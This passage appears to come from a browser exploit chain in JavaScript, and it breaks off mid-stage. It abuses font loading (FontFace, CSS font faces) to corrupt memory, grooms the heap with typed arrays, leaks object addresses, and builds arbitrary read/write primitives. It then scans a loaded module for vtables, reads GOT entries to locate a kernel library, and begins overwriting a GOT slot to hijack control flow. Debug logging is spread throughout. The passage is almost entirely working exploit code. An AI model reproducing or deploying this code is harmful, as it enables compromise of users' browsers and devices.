              (v0[0] === s0.baseLo && v0[1] === s0.baseHi && l0[0] === 0x350 && l0[1] === 0))
          ) {
            foundView = [clo, chi];
            viewOff = co;
          }
        }
        if (candLines.length < 8) candLines.push(line);
      }
      sb(
        'FONTSEG_S2_PROPS',
        'who=' + label + '|n=' + candTotal + '|' + candLines.join(';').slice(0, 1400),
      );
      if (!foundView && slot0Off >= 0) {
        var sv = sr2R64(slot0Off + 16);
        var sl = sr2R64(slot0Off + 24);
        var sb0 = sr2R64(slot0Off + 32);
        var sm = sr2R8(slot0Off + 40);
        sb(
          'FONTSEG_S2_SLOT0VIEW',
          'who=' + label +
            '|vec=' + sr2Ptr(sv[0], sv[1]) +
            '|len=' + sr2Ptr(sl[0], sl[1]) +
            '|bo=' + sr2Ptr(sb0[0], sb0[1]) +
            '|mode=' + sm,
        );
        if (sm === 0x58 && sl[0] === 0x40 && sl[1] === 0 && sb0[0] === 0 && sb0[1] === 0) {
          foundView = [slot0[0], slot0[1]];
          viewOff = slot0Off;
        }
      }
      if (!foundView && (slot0[0] !== 0 || slot0[1] !== 0)) {
        var sLo = slot0[0] >>> 0;
        var sHi = slot0[1] >>> 0;
        if ((sLo & 0xf) === 0 && sHi !== 0 && sHi < 0x10000) foundView = [sLo, sHi];
      }
      if (foundView) {
        sb(
          'FONTSEG_S2_VIEW',
          'who=' + label + '|found=1|ptr=' + sr2Ptr(foundView[0], foundView[1]) + '|off=' + viewOff,
        );
      } else {
        sb('FONTSEG_S2_VIEW', 'who=' + label + '|found=0');
      }
      return foundView;
    }
    try {
      sb('FONTSEG_SREAD2', 'start|spray=' + sprayCount + '|sprayAt=' + sprayAt);
      sb('FONTSEG_S2_EARLY', 'arrs=' + window.__rcTarget.arrs.length + '|target=1');
      var face0 = new FontFace('RC0Fam', 'local(Arial)');
      sr2HookFace(face0);
      document.fonts.add(face0);
      var w0 = sr2Trigger(0, 'RC0Fam', 'zero', 0, 0, 1);
      var bufs0 = sr.sprays[0];
      var s0 = scanBuffers(bufs0, 'FONTSEG_S0SCAN', true);
      sb(
        'FONTSEG_S0_META',
        'w=' + w0 + '|hits=' + s0.hits + '|idx=' + s0.index + '|base_lo=' + hex32(s0.baseLo) + '|base_hi=' + hex32(s0.baseHi) + '|acc_lo=' + hex32(s0.accLo) + '|acc_hi=' + hex32(s0.accHi),
      );
      if (s0.index < 0) {
        sb('FONTSEG_SREAD2', 'stage0=miss');
        return;
      }
      var winBuf = bufs0[s0.index];
      var winView = new Uint8Array(winBuf);
      window.__rcWin = { buf: winBuf, view: winView };
      window.__rcKeep.push(winBuf);
      window.__rcKeep.push(winView);
      var marker = [
        0x52, 0x43, 0x32, 0x4d, 0x41, 0x52, 0x4b, 0x31,
        s0.baseLo & 255, (s0.baseLo >>> 8) & 255, (s0.baseLo >>> 16) & 255, (s0.baseLo >>> 24) & 255,
        s0.baseHi & 255, (s0.baseHi >>> 8) & 255, (s0.baseHi >>> 16) & 255, (s0.baseHi >>> 24) & 255,
      ];
      for (var mi = 0; mi < 16; mi++) winView[mi] = marker[mi];
      sb('FONTSEG_S0_MARK', 'marker=' + hex32(s0.baseLo) + ':' + hex32(s0.baseHi));
      var face1 = new FontFace('RC1Fam', 'local(Arial)');
      sr2HookFace(face1);
      document.fonts.add(face1);
      var w1 = sr2Trigger(1, 'RC1Fam', 'strings', 0, 0, 1);
      var strs1 = sr.strings[1];
      var s1 = scanStrings(strs1, 'FONTSEG_S1SCAN', true);
      sb(
        'FONTSEG_S1_META',
        'w=' + w1 + '|hits=' + s1.hits + '|idx=' + s1.index + '|off=' + s1.off + '|self_lo=' + hex32(s1.selfLo) + '|self_hi=' + hex32(s1.selfHi) + '|acc_lo=' + hex32(s1.accLo) + '|acc_hi=' + hex32(s1.accHi),
      );
      if (s1.index < 0) {
        sb('FONTSEG_SREAD2', 'stage1=miss');
        return;
      }
      sr2CSSFace('RC2Fam', '');
      var w2 = sr2Trigger(2, 'RC2Fam', 'fake', s1.selfLo, s1.selfHi, 1);
      var hitStr = strs1[s1.index];
      var readLen = 0;
      try {
        readLen = hitStr.length;
      } catch (lenError) {
        readLen = -1;
      }
      sb('FONTSEG_S2_META', 'w=' + w2 + '|len=' + readLen + '|bufs=' + (sr.sprays[2] ? sr.sprays[2].length : 0));
      if (readLen !== 0x7fffffff) {
        sb('FONTSEG_SREAD2', 'stage2=miss|len=' + readLen);
        return;
      }
      var scanLimit = 32 * 1024 * 1024;
      var moff = sr2FindMarker(hitStr, marker, scanLimit);
      if (moff < 0) {
        sb('FONTSEG_S2_ANCHOR', 'found=0|limit=' + scanLimit);
        return;
      }
      var acc2 = sr2Sub(s0.baseLo, s0.baseHi, moff);
      sb(
        'FONTSEG_S2_ANCHOR',
        'found=1|moff=' + moff + '|acc2_lo=' + hex32(acc2[0]) + '|acc2_hi=' + hex32(acc2[1]) + '|b_lo=' + hex32(s0.baseLo) + '|b_hi=' + hex32(s0.baseHi) + '|magic=' + magicCount,
      );
      winLo = acc2[0];
      winHi = acc2[1];
      winSize = moff + 848;
      var winEnd = addWords(winLo, winHi, winSize);
      sb(
        'FONTSEG_S2_WIN',
        'size=' + winSize + '|lo=' + sr2Ptr(winLo, winHi) + '|end=' + sr2Ptr(winEnd[0], winEnd[1]),
      );
      var magicInfo = sr2AnalyzeMagic('s2');
      if (!magicInfo) {
        sb('FONTSEG_S2_RESULT', 'ok=0|reason=no_magic');
        return;
      }
      var lensEntry = magicInfo.lens;
      var lensView = targetViews[lensEntry.gid];
      var lensVal = sr2AddrVal(lensEntry.lo, lensEntry.hi);
      var probeEntry = magicInfo.groups[0];
      var probeArr = window.__rcTarget.arrs[probeEntry.arrId];
      var probeHit = probeEntry.hitOff;
      var sharedBuf = new ArrayBuffer(64);
      window.__rcKeep.push(sharedBuf);
      var testView = new Uint8Array(sharedBuf);
      window.__rcKeep.push(testView);
      var beforeA = sr2Raw32(hitStr, probeHit);
      var beforeLo = sr2Raw32(hitStr, probeHit + 8);
      var beforeHi = sr2Raw32(hitStr, probeHit + 12);
      probeArr[0] = 0x12345678;
      probeArr[1] = testView;
      var afterA = sr2Raw32(hitStr, probeHit);
      var afterTag = sr2Raw32(hitStr, probeHit + 4);
      var afterLo = sr2Raw32(hitStr, probeHit + 8);
      var afterHi = sr2Raw32(hitStr, probeHit + 12);
      sb(
        'FONTSEG_S2_PROBE',
        'beforeA=' + hex32(beforeA) +
          '|beforeSlot=' + sr2Ptr(beforeLo, beforeHi) +
          '|afterA=' + hex32(afterA) +
          '|afterTag=' + hex32(afterTag) +
          '|afterSlot=' + sr2Ptr(afterLo, afterHi),
      );
      window.__rcFnLeaks = {};
      function sr2LeakObj(name, obj) {
        if (!obj) return;
        try {
          probeArr[1] = obj;
          var llo = sr2Raw32(hitStr, probeHit + 8);
          var lhi = sr2Raw32(hitStr, probeHit + 12);
          window.__rcFnLeaks[name] = [llo, lhi];
          sb('FONTSEG_FNLEAK', 'name=' + name + '|ptr=' + sr2Ptr(llo, lhi));
        } catch (eLeak) {
          sb('FONTSEG_FNLEAK', 'name=' + name + '|err=1');
        }
      }
      sr2LeakObj('mainSin', Math.sin);
      sr2LeakObj('mainCos', Math.cos);
      probeArr[1] = testView;
      var sampleViews = [];
      var groomHolder = [];
      window.__rcTarget.groom = groomHolder;
      window.__rcTarget.samples = sampleViews;
      for (var gb = 0; gb < 16; gb++) {
        for (var gi = 0; gi < 512; gi++) groomHolder.push(new Uint8Array(sharedBuf));
        var sv = groomHolder[groomHolder.length - 1];
        probeArr[1] = sv;
        var slo = sr2Raw32(hitStr, probeHit + 8);
        var shi = sr2Raw32(hitStr, probeHit + 12);
        sampleViews.push({ view: sv, lo: slo, hi: shi });
        sb(
          'FONTSEG_S2_VGROOM',
          'batch=' + gb + '|views=' + groomHolder.length + '|sample=' + sr2Ptr(slo, shi),
        );
      }
      sb(
        'FONTSEG_S3_START',
        'lens_gid=' + lensEntry.gid + '|lens=' + sr2Ptr(lensEntry.lo, lensEntry.hi) + '|groups=' + magicInfo.groups.length,
      );
      var t3 = addWords(lensEntry.lo, lensEntry.hi, 8);
      sr2CSSFace('RCS3Fam', 'U+0-0, U+100-10FFFF');
      var w3 = sr2Trigger(3, 'RCS3Fam', 'fake', t3[0], t3[1], 2);
      var bo3 = 0;
      var len3 = 0;
      try {
        bo3 = lensView.byteOffset;
        len3 = lensView.length;
      } catch (s3e) {
        sb(
          'FONTSEG_S3_ERR',
          'stage=read|name=' + encodeURIComponent(s3e.name) + '|msg=' + encodeURIComponent(String(s3e.message || '').slice(0, 100)),
        );
        return;
      }
      var p3Val = Number(bo3);
      var p3Lo = p3Val >>> 0;
      var p3Hi = Math.floor(p3Val / 4294967296) >>> 0;
      sb(
        'FONTSEG_S3_META',
        'w=' + w3 +
          '|gid=' + lensEntry.gid +
          '|obj=' + sr2Ptr(lensEntry.lo, lensEntry.hi) +
          '|len=' + String(len3) +
          '|bo=' + String(bo3) +
          '|p3=' + sr2Ptr(p3Lo, p3Hi),
      );
      if (!(p3Val > 0) || !(len3 > 4294967295)) {
        sb('FONTSEG_S3_FAIL', 'reason=corrupt|len=' + String(len3) + '|bo=' + String(bo3));
        return;
      }
      var postLen = 0;
      var postMark = 0;
      var postSlotLo = 0;
      var postSlotHi = 0;
      try {
        postLen = hitStr.length;
        postMark = sr2Byte(hitStr, moff);
        postSlotLo = sr2Raw32(hitStr, probeHit + 8);
        postSlotHi = sr2Raw32(hitStr, probeHit + 12);
      } catch (ePost) {}
      sb(
        'FONTSEG_S3_POST',
        'len=' + postLen + '|mark=' + postMark + '|slot1=' + sr2Ptr(postSlotLo, postSlotHi),
      );
      var bestB = null;
      for (var bi2 = 0; bi2 < magicInfo.groups.length; bi2++) {
        var ge = magicInfo.groups[bi2];
        if (ge.gid === lensEntry.gid) continue;
        var gval = sr2AddrVal(ge.lo, ge.hi);
        if (gval >= p3Val && (!bestB || gval > sr2AddrVal(bestB.lo, bestB.hi))) {
          bestB = { view: targetViews[ge.gid], lo: ge.lo, hi: ge.hi, gid: ge.gid, arrId: ge.arrId, hitOff: ge.hitOff, src: 'magic' };
        }
      }
      if (!bestB) {
        for (var si = 0; si < sampleViews.length; si++) {
          var se = sampleViews[si];
          var sval = sr2AddrVal(se.lo, se.hi);
          if (sval >= p3Val && (!bestB || sval > sr2AddrVal(bestB.lo, bestB.hi))) {
            bestB = { view: se.view, lo: se.lo, hi: se.hi, gid: -1, arrId: -1, hitOff: probeHit, src: 'pregroom' + si };
          }
        }
      }
      if (!bestB && postLen === 0x7fffffff && postMark === 0x52) {
        for (var gb2 = 0; gb2 < 8 && !bestB; gb2++) {
          for (var gi2 = 0; gi2 < 512; gi2++) groomHolder.push(new Uint8Array(sharedBuf));
          var sv2 = groomHolder[groomHolder.length - 1];
          probeArr[1] = sv2;
          var slo2 = sr2Raw32(hitStr, probeHit + 8);
          var shi2 = sr2Raw32(hitStr, probeHit + 12);
          var sval2 = sr2AddrVal(slo2, shi2);
          sb(
            'FONTSEG_S3_VGROOM',
            'batch=' + gb2 +
              '|views=' + groomHolder.length +
              '|sample=' + sr2Ptr(slo2, shi2) +
              '|p3=' + sr2Ptr(p3Lo, p3Hi) +
              '|delta=' + (sval2 - p3Val),
          );
          if (sval2 >= p3Val) {
            bestB = { view: sv2, lo: slo2, hi: shi2, gid: -1, arrId: -1, hitOff: probeHit, src: 'postgroom' + gb2 };
          }
        }
      }
      if (!bestB) {
        sb(
          'FONTSEG_S3_NOB',
          'p3=' + sr2Ptr(p3Lo, p3Hi) +
            '|max=' + sr2Ptr(magicInfo.max.lo, magicInfo.max.hi) +
            '|lens=' + sr2Ptr(lensEntry.lo, lensEntry.hi) +
            '|post=' + postLen + ':' + postMark +
            '|reason=groom_exhausted',
        );
        return;
      }
      var bView = bestB.view;
      var bVal = sr2AddrVal(bestB.lo, bestB.hi);
      sb(
        'FONTSEG_S3_PICKB',
        'src=' + bestB.src + '|gid=' + bestB.gid + '|ptr=' + sr2Ptr(bestB.lo, bestB.hi) + '|delta=' + (bVal - p3Val) + '|arrId=' + bestB.arrId + '|hitOff=' + bestB.hitOff,
      );
      function s3AIndex(lo, hi) {
        return sr2AddrVal(lo, hi) - p3Val;
      }
      function s3Put64(lo, hi, valLo, valHi) {
        var idx = s3AIndex(lo, hi);
        if (idx < 0 || idx + 8 > len3) return -1;
        for (var k = 0; k < 8; k++) {
          var bv = k < 4 ? ((valLo >>> 0) >>> (k * 8)) & 255 : ((valHi >>> 0) >>> ((k - 4) * 8)) & 255;
          lensView[idx + k] = bv;
        }
        return idx;
      }
      var bLenAddr = addWords(bestB.lo, bestB.hi, 24);
      var bBoAddr = addWords(bestB.lo, bestB.hi, 32);
      var bVecAddr = addWords(bestB.lo, bestB.hi, 16);
      var iLen = s3Put64(bLenAddr[0], bLenAddr[1], 0x7fffffff, 0);
      var iBo = s3Put64(bBoAddr[0], bBoAddr[1], 0, 0);
      var iVec = s3Put64(bVecAddr[0], bVecAddr[1], bestB.lo, bestB.hi);
      sb(
        'FONTSEG_S3_BFIELDS',
        'iLen=' + iLen + '|iBo=' + iBo + '|iVec=' + iVec + '|bLen=' + sr2Ptr(bLenAddr[0], bLenAddr[1]),
      );
      if (iLen < 0 || iBo < 0 || iVec < 0) return;
      var selfBytes = '';
      try {
        for (var rb = 0; rb < 48; rb++) {
          var hb = (bView[rb] & 255).toString(16);
          selfBytes += hb.length < 2 ? '0' + hb : hb;
        }
      } catch (rbe) {
        selfBytes = 'ERR';
      }
      sb('FONTSEG_S3_BHEAD', 'hex=' + selfBytes);
      var iVec2 = s3Put64(bVecAddr[0], bVecAddr[1], s0.baseLo, s0.baseHi);
      var before800 = 0;
      try {
        before800 = winView[800] & 255;
      } catch (eW) {}
      try {
        bView[800] = 0x5a;
      } catch (eBW) {
        sb('FONTSEG_S3_BWERR', 'msg=' + encodeURIComponent(String(eBW.message || '').slice(0, 80)));
      }
      var after800 = 0;
      var bRead0 = 0;
      try {
        after800 = winView[800] & 255;
        bRead0 = bView[0] & 255;
      } catch (eR) {}
      sb('FONTSEG_S3_ARW', 'iVec2=' + iVec2 + '|before=' + before800 + '|after=' + after800 + '|marker0=' + bRead0);
      sb(
        'FONTSEG_S2_RESULT',
        'ok=1|arw_probe=1|lens=' + sr2Ptr(lensEntry.lo, lensEntry.hi) + '|p3=' + sr2Ptr(p3Lo, p3Hi) + '|B=' + sr2Ptr(bestB.lo, bestB.hi),
      );

      // ---- KRECON: read-only process-object walk + module/libkernel discovery ----
      function krVal(p) {
        return sr2AddrVal(p[0], p[1]);
      }
      function krIsHeap(p) {
        var v = krVal(p);
        return v >= 0x1000000000 && v <= 0x1003000000 && v % 8 === 0;
      }
      function krIsLib(p) {
        var v = krVal(p);
        return v >= 0x800000000 && v < 0x900000000;
      }
      function krIsThreadPtr(p) {
        var v = krVal(p);
        if (v % 8 !== 0) return false;
        if (v >= 0x800000000 && v < 0x900000000) {
          if (v >= kModVal && v < kModVal + 0x4000000) return false;
          return true;
        }
        return v >= 0x1000000000 && v < 0x1004000000;
      }
      function krBase(p) {
        var idx = s3Put64(bVecAddr[0], bVecAddr[1], p[0], p[1]);
        if (idx < 0) throw new Error('kr_base');
      }
      function krR32(p, off) {
        krBase(p);
        return (
          (bView[off] | (bView[off + 1] << 8) | (bView[off + 2] << 16) | (bView[off + 3] << 24)) >>> 0
        );
      }
      function krR64(p, off) {
        krBase(p);
        var lo = (
          bView[off] | (bView[off + 1] << 8) | (bView[off + 2] << 16) | (bView[off + 3] << 24)
        ) >>> 0;
        var hi = (
          bView[off + 4] | (bView[off + 5] << 8) | (bView[off + 6] << 16) | (bView[off + 7] << 24)
        ) >>> 0;
        return [lo, hi];
      }
      function krHex(p) {
        return hex32(p[0]) + ':' + hex32(p[1]);
      }
      function krEq(a, b) {
        return a[0] === b[0] && a[1] === b[1];
      }
      if (window.RC && window.RC.fastStages) {
        try {
          function fSplit(v) {
            return [(v % 4294967296) >>> 0, Math.floor(v / 4294967296) >>> 0];
          }
          function fHex64(v) {
            var sp = fSplit(v);
            return hex32(sp[0]) + ':' + hex32(sp[1]);
          }
          function fPut32(a, off, x) {
            x = x >>> 0;
            for (var j = 0; j < 4; j++) a[off + j] = (x >>> (8 * j)) & 255;
          }
          function fPut64(a, off, x) {
            fPut32(a, off, (x % 4294967296) >>> 0);
            fPut32(a, off + 4, Math.floor(x / 4294967296) >>> 0);
          }
          function fwPut64(off, x) {
            fPut32(winView, off, (x % 4294967296) >>> 0);
            fPut32(winView, off + 4, Math.floor(x / 4294967296) >>> 0);
          }
          function fRead64(p, off) {
            var q = krR64(p, off);
            return sr2AddrVal(q[0], q[1]);
          }
          var fAcc = [p3Lo, p3Hi];
          var fFace = krR64(fAcc, 0x20);
          if (!krIsHeap(fFace)) {
            sb('KRECON_FAST_ERR', 'reason=face|face=' + krHex(fFace));
            return;
          }
          var fWeak = krR64(fFace, 0x68);
          if (!krIsHeap(fWeak)) {
            sb('KRECON_FAST_ERR', 'reason=weak|weak=' + krHex(fWeak));
            return;
          }
          var fClient = krR64(fWeak, 8);
          if (!krIsHeap(fClient)) {
            sb('KRECON_FAST_ERR', 'reason=client|client=' + krHex(fClient));
            return;
          }
          var fClientVt = krR64(fClient, 0);
          var fPrimVt = krR64(sr2Sub(fClient[0], fClient[1], 0x20), 0);
          var fModVal = 0;
          var fModP = null;
          var fModCands = [
            { p: fClientVt, rva: 0x324db90 },
            { p: fPrimVt, rva: 0x324db28 },
          ];
          for (var fmc = 0; fmc < fModCands.length; fmc++) {
            var fmcP = sr2Sub(fModCands[fmc].p[0], fModCands[fmc].p[1], fModCands[fmc].rva);
            var fmcV = krVal(fmcP);
            if (fmcV >= 0x800000000 && fmcV < 0x900000000 && fmcV % 0x4000 === 0) {
              fModP = fmcP;
              fModVal = fmcV;
              break;
            }
          }
          if (!fModP) {
            sb('KRECON_FAST_ERR', 'reason=mod|clientvt=' + krHex(fClientVt) + '|primvt=' + krHex(fPrimVt));
            return;
          }
          if (window.RC.fastDataScan) {
            try {
              var dsReadStart = 0x313a020;
              var dsScanStart = 0x313a030;
              var dsScanEnd = 0x3350000;
              var dsKnownStart = 0x313a030;
              var dsKnownEnd = 0x314f830;
              var dsTrivD0 = fModVal + 0x1750;
              var dsTrivD1 = fModVal + 0x4e0c0;
              krBase(fSplit(fModVal + dsReadStart));
              function dsQ(off) {
                var lo = (
                  bView[off] | (bView[off + 1] << 8) | (bView[off + 2] << 16) | (bView[off + 3] << 24)
                ) >>> 0;
                var hi = (
                  bView[off + 4] | (bView[off + 5] << 8) | (bView[off + 6] << 16) | (bView[off + 7] << 24)
                ) >>> 0;
                return hi * 4294967296 + lo;
              }
              function dsCode(v) {
                return v >= fModVal + 0x1000 && v < fModVal + 0x2d00000;
              }
              sb(
                'KRECON_DSCAN_META',
                'mod=' + fHex64(fModVal) +
                  '|read=0x' + dsReadStart.toString(16) +
                  '|start=0x' + dsScanStart.toString(16) +
                  '|end=0x' + dsScanEnd.toString(16) +
                  '|known=0x' + dsKnownStart.toString(16) + '-0x' + dsKnownEnd.toString(16) +
                  '|d0=0x' + (dsTrivD0 - fModVal).toString(16) +
                  '|d1=0x' + (dsTrivD1 - fModVal).toString(16),
              );
              var dsPhaseN = [0, 0, 0, 0, 0, 0, 0, 0];
              var dsPhaseT = [0, 0, 0, 0, 0, 0, 0, 0];
              var dsLast = [-1, -1, -1, -1, -1, -1, -1, -1];
              var dsRunStart = [0, 0, 0, 0, 0, 0, 0, 0];
              var dsRunLen = [0, 0, 0, 0, 0, 0, 0, 0];
              var dsRunTriv = [0, 0, 0, 0, 0, 0, 0, 0];
              var dsRuns = [];
              function dsCloseRun(p) {
                if (dsRunLen[p] > 0) {
                  dsRuns.push({
                    p: p,
                    start: dsRunStart[p],
                    end: dsRunStart[p] + 0x40 * (dsRunLen[p] - 1),
                    n: dsRunLen[p],
                    t: dsRunTriv[p],
                  });
                  dsRunLen[p] = 0;
                  dsRunTriv[p] = 0;
                }
              }
              var dsTotal = 0;
              var dsTriv = 0;
              var dsOut = [];
              var dsOutTotal = 0;
              var dsMaxVt = dsScanEnd - 0x18;
              var dsQa = dsQ(0);
              var dsQb = dsQ(8);
              for (var dsVt = dsScanStart; dsVt <= dsMaxVt; dsVt += 8) {
                var dsO = dsVt - dsReadStart;
                var dsS0 = dsQ(dsO);
                if (dsQa === 0 && dsQb === 0) {
                  var dsS1 = dsQ(dsO + 8);
                  var dsS2 = dsQ(dsO + 0x10);
                  if (dsCode(dsS0) && dsCode(dsS1) && dsCode(dsS2)) {
                    var dsP = (dsVt >>> 3) & 7;
                    dsTotal++;
                    dsPhaseN[dsP]++;
                    if (dsLast[dsP] !== dsVt - 0x40) {
                      dsCloseRun(dsP);
                      dsRunStart[dsP] = dsVt;
                      dsRunLen[dsP] = 1;
                    } else {
                      dsRunLen[dsP]++;
                    }
                    dsLast[dsP] = dsVt;
                    if (dsS0 === dsTrivD0 && dsS1 === dsTrivD1) {
                      dsTriv++;
                      dsPhaseT[dsP]++;
                      dsRunTriv[dsP]++;
                      if (dsVt < dsKnownStart || dsVt > dsKnownEnd) {
                        dsOutTotal++;
                        if (dsOut.length < 256) {
                          dsOut.push('0x' + dsVt.toString(16) + ':0x' + (dsS2 - fModVal).toString(16));
                        }
                      }
                    }
                  }
                }
                dsQa = dsQb;
                dsQb = dsS0;
              }
              for (var dsP2 = 0; dsP2 < 8; dsP2++) dsCloseRun(dsP2);
              dsRuns.sort(function (a, b) {
                return b.n - a.n || a.start - b.start;
              });
              var dsRuns2 = 0;
              for (var dsR3 = 0; dsR3 < dsRuns.length; dsR3++) if (dsRuns[dsR3].n >= 2) dsRuns2++;
              var dsPhS = [];
              for (var dsP3 = 0; dsP3 < 8; dsP3++) {
                dsPhS.push('p' + dsP3 + '=' + dsPhaseN[dsP3] + '/' + dsPhaseT[dsP3]);
              }
              sb(
                'KRECON_DSCAN_SUM',
                'total=' + dsTotal +
                  '|triv=' + dsTriv +
                  '|out=' + dsOutTotal +
                  '|outShown=' + dsOut.length +
                  '|runs=' + dsRuns.length +
                  '|runs2=' + dsRuns2 +
                  '|phases=' + dsPhS.join(','),
              );
              var dsTop = dsRuns.slice(0, 48);
              var dsTopS = [];
              for (var dsR = 0; dsR < dsTop.length; dsR++) {
                var dsE = dsTop[dsR];
                dsTopS.push(
                  'p' + dsE.p +
                    ':0x' + dsE.start.toString(16) +
                    '-0x' + dsE.end.toString(16) +
                    ':n' + dsE.n +
                    ':t' + dsE.t,
                );
              }
              for (var dsC = 0; dsC * 12 < dsTopS.length; dsC++) {
                sb('KRECON_DSCAN_RUN_' + dsC, dsTopS.slice(dsC * 12, (dsC + 1) * 12).join(','));
              }
              for (var dsO2 = 0; dsO2 * 48 < dsOut.length; dsO2++) {
                sb('KRECON_DSCAN_OUT_' + dsO2, dsOut.slice(dsO2 * 48, (dsO2 + 1) * 48).join(','));
              }
            } catch (eDs) {
              sb(
                'KRECON_DSCAN_ERR',
                'name=' + encodeURIComponent(String((eDs && eDs.name) || '')) +
                  '|msg=' + encodeURIComponent(String((eDs && eDs.message) || '').slice(0, 120)),
              );
            }
            return;
          }
          if (window.RC.fastScan2) {
            try {
              function s2Q(off) {
                var lo = (
                  bView[off] | (bView[off + 1] << 8) | (bView[off + 2] << 16) | (bView[off + 3] << 24)
                ) >>> 0;
                var hi = (
                  bView[off + 4] | (bView[off + 5] << 8) | (bView[off + 6] << 16) | (bView[off + 7] << 24)
                ) >>> 0;
                return hi * 4294967296 + lo;
              }
              function s2Code(v) {
                return v >= fModVal + 0x1000 && v < fModVal + 0x2d00000;
              }
              var s2TrivD0 = fModVal + 0x1750;
              var s2TrivD1 = fModVal + 0x4e0c0;
              function s2Scan(tag, start, end) {
                sb(
                  'KRECON_D2_META_' + tag,
                  'start=0x' + start.toString(16) + '|end=0x' + end.toString(16),
                );
                krBase(fSplit(fModVal + start));
                var total = 0;
                var triv = 0;
                var outTotal = 0;
                var outs = [];
                var runs = [];
                var phaseN = [0, 0, 0, 0, 0, 0, 0, 0];
                var phaseT = [0, 0, 0, 0, 0, 0, 0, 0];
                var last = [-1, -1, -1, -1, -1, -1, -1, -1];
                var rStart = [0, 0, 0, 0, 0, 0, 0, 0];
                var rLen = [0, 0, 0, 0, 0, 0, 0, 0];
                var rTriv = [0, 0, 0, 0, 0, 0, 0, 0];
                function closeRun(p) {
                  if (rLen[p] > 0) {
                    runs.push({
                      p: p,
                      start: rStart[p],
                      end: rStart[p] + 0x40 * (rLen[p] - 1),
                      n: rLen[p],
                      t: rTriv[p],
                    });
                    rLen[p] = 0;
                    rTriv[p] = 0;
                  }
                }
                for (var vt = start + 0x10; vt <= end - 0x18; vt += 8) {
                  var off = vt - start;
                  if (s2Q(off - 0x10) !== 0 || s2Q(off - 8) !== 0) continue;
                  var s0 = s2Q(off);
                  var s1 = s2Q(off + 8);
                  var s2 = s2Q(off + 0x10);
                  if (!s2Code(s0) || !s2Code(s1) || !s2Code(s2)) continue;
                  var p = (vt >>> 3) & 7;
                  total++;
                  phaseN[p]++;
                  if (last[p] !== vt - 0x40) {
                    closeRun(p);
                    rStart[p] = vt;
                    rLen[p] = 1;
                  } else {
                    rLen[p]++;
                  }
                  last[p] = vt;
                  if (s0 === s2TrivD0 && s1 === s2TrivD1) {
                    triv++;
                    phaseT[p]++;
                    rTriv[p]++;
                    outTotal++;
                    if (outs.length < 256) {
                      outs.push('0x' + vt.toString(16) + ':0x' + (s2 - fModVal).toString(16));
                    }
                  }
                }
                for (var p2 = 0; p2 < 8; p2++) closeRun(p2);
                runs.sort(function (a, b) {
                  return b.n - a.n || a.start - b.start;
                });
                var ph = [];
                for (var p3 = 0; p3 < 8; p3++) ph.push('p' + p3 + '=' + phaseN[p3] + '/' + phaseT[p3]);
                sb(
                  'KRECON_D2_SUM_' + tag,
                  'total=' + total +
                    '|triv=' + triv +
                    '|outs=' + outTotal +
                    '|outsShown=' + outs.length +
                    '|runs=' + runs.length +
                    '|phases=' + ph.join(','),
                );
                var top = runs.slice(0, 32);
                var topS = [];
                for (var ri = 0; ri < top.length; ri++) {
                  var e = top[ri];
                  topS.push(
                    'p' + e.p + ':0x' + e.start.toString(16) + '-0x' + e.end.toString(16) + ':n' + e.n + ':t' + e.t,
                  );
                }
                for (var rc = 0; rc * 12 < topS.length; rc++) {
                  sb('KRECON_D2_RUN_' + tag + '_' + rc, topS.slice(rc * 12, (rc + 1) * 12).join(','));
                }
                for (var oc = 0; oc * 48 < outs.length; oc++) {
                  sb('KRECON_D2_OUT_' + tag + '_' + oc, outs.slice(oc * 48, (oc + 1) * 48).join(','));
                }
              }
              s2Scan('A', 0x3134000, 0x313a030);
              s2Scan('B', 0x3350000, 0x3354900);
              s2Scan('C', 0x3358000, 0x33690b0);
            } catch (eS2) {
              sb(
                'KRECON_D2_ERR',
                'name=' + encodeURIComponent(String((eS2 && eS2.name) || '')) +
                  '|msg=' + encodeURIComponent(String((eS2 && eS2.message) || '').slice(0, 120)),
              );
            }
            return;
          }
          var fGotBase = addWords(fModP[0], fModP[1], 0x3352240);
          var fTimeQ = krR64(addWords(fGotBase[0], fGotBase[1], 339 * 8), 0);
          var fTimeVal = sr2AddrVal(fTimeQ[0], fTimeQ[1]);
          var fGetpidQ = krR64(addWords(fGotBase[0], fGotBase[1], 14 * 8), 0);
          var fGetpidVal = sr2AddrVal(fGetpidQ[0], fGetpidQ[1]);
          var fLkVal = fGetpidVal - 0xf890;
          if (window.RC.fastGot) {
            try {
              var fgMemSlot = addWords(fGotBase[0], fGotBase[1], 1231 * 8);
              var fgTimeSlot = addWords(fGotBase[0], fGotBase[1], 339 * 8);
              var fgMemQ = krR64(fgMemSlot, 0);
              var fgOldVal = sr2AddrVal(fgMemQ[0], fgMemQ[1]);
              var fgWantOld = fTimeVal - 0x9f30;
              sb(
                'KRECON_GOT_META',
                'mem=' + krHex(fgMemSlot) +
                  '|timeSlot=' + krHex(fgTimeSlot) +
                  '|old=' + fHex64(fgOldVal) +
                  '|time=' + fHex64(fTimeVal) +
                  '|wantOld=' + fHex64(fgWantOld),
              );
              if (fgOldVal !== fgWantOld) {
                sb('KRECON_GOT_ERR', 'guard|old=' + fHex64(fgOldVal) + '|want=' + fHex64(fgWantOld));
                return;
              }
              sb('KRECON_GOT_PROBE_PRE', 'slot=' + krHex(fgMemSlot) + '|old=' + fHex64(fgOldVal));
              krBase(fgMemSlot);
              for (var fg0 = 0; fg0 < 4; fg0++) bView[fg0] = (fgMemQ[0] >>> (8 * fg0)) & 255;
              for (var fg1 = 0; fg1 < 4; fg1++) bView[4 + fg1] = (fgMemQ[1] >>> (8 * fg1)) & 255;
              var fgRbA = krR64(fgMemSlot, 0);
              var fgProbeOk = krEq(fgRbA, fgMemQ) ? 1 : 0;
              sb(
                'KRECON_GOT_PROBE_POST',
                'rb=' + fHex64(sr2AddrVal(fgRbA[0], fgRbA[1])) + '|ok=' + fgProbeOk,
              );
              if (!fgProbeOk) return;
              var fgBuf = new ArrayBuffer(0x100);
              var fgFill = new Uint8Array(fgBuf);
              for (var fg2 = 0; fg2 < fgFill.length; fg2++) fgFill[fg2] = 0x41;
              fgBuf.slice(0);
              var fgT0 = Math.floor(Date.now() / 1000);
              sb(
                'KRECON_GOT_HIJACK_PRE',
                'slot=' + krHex(fgMemSlot) +
                  '|old=' + fHex64(fgOldVal) +
                  '|new=' + fHex64(fTimeVal) +
                  '|len=256',
              );
              var fgOut = null;
              var fgThrown = 0;
              var fgArmed = 0;
              try {
                krBase(fgMemSlot);
                fgArmed = 1;
                for (var fg3 = 0; fg3 < 4; fg3++) bView[fg3] = (fTimeQ[0] >>> (8 * fg3)) & 255;
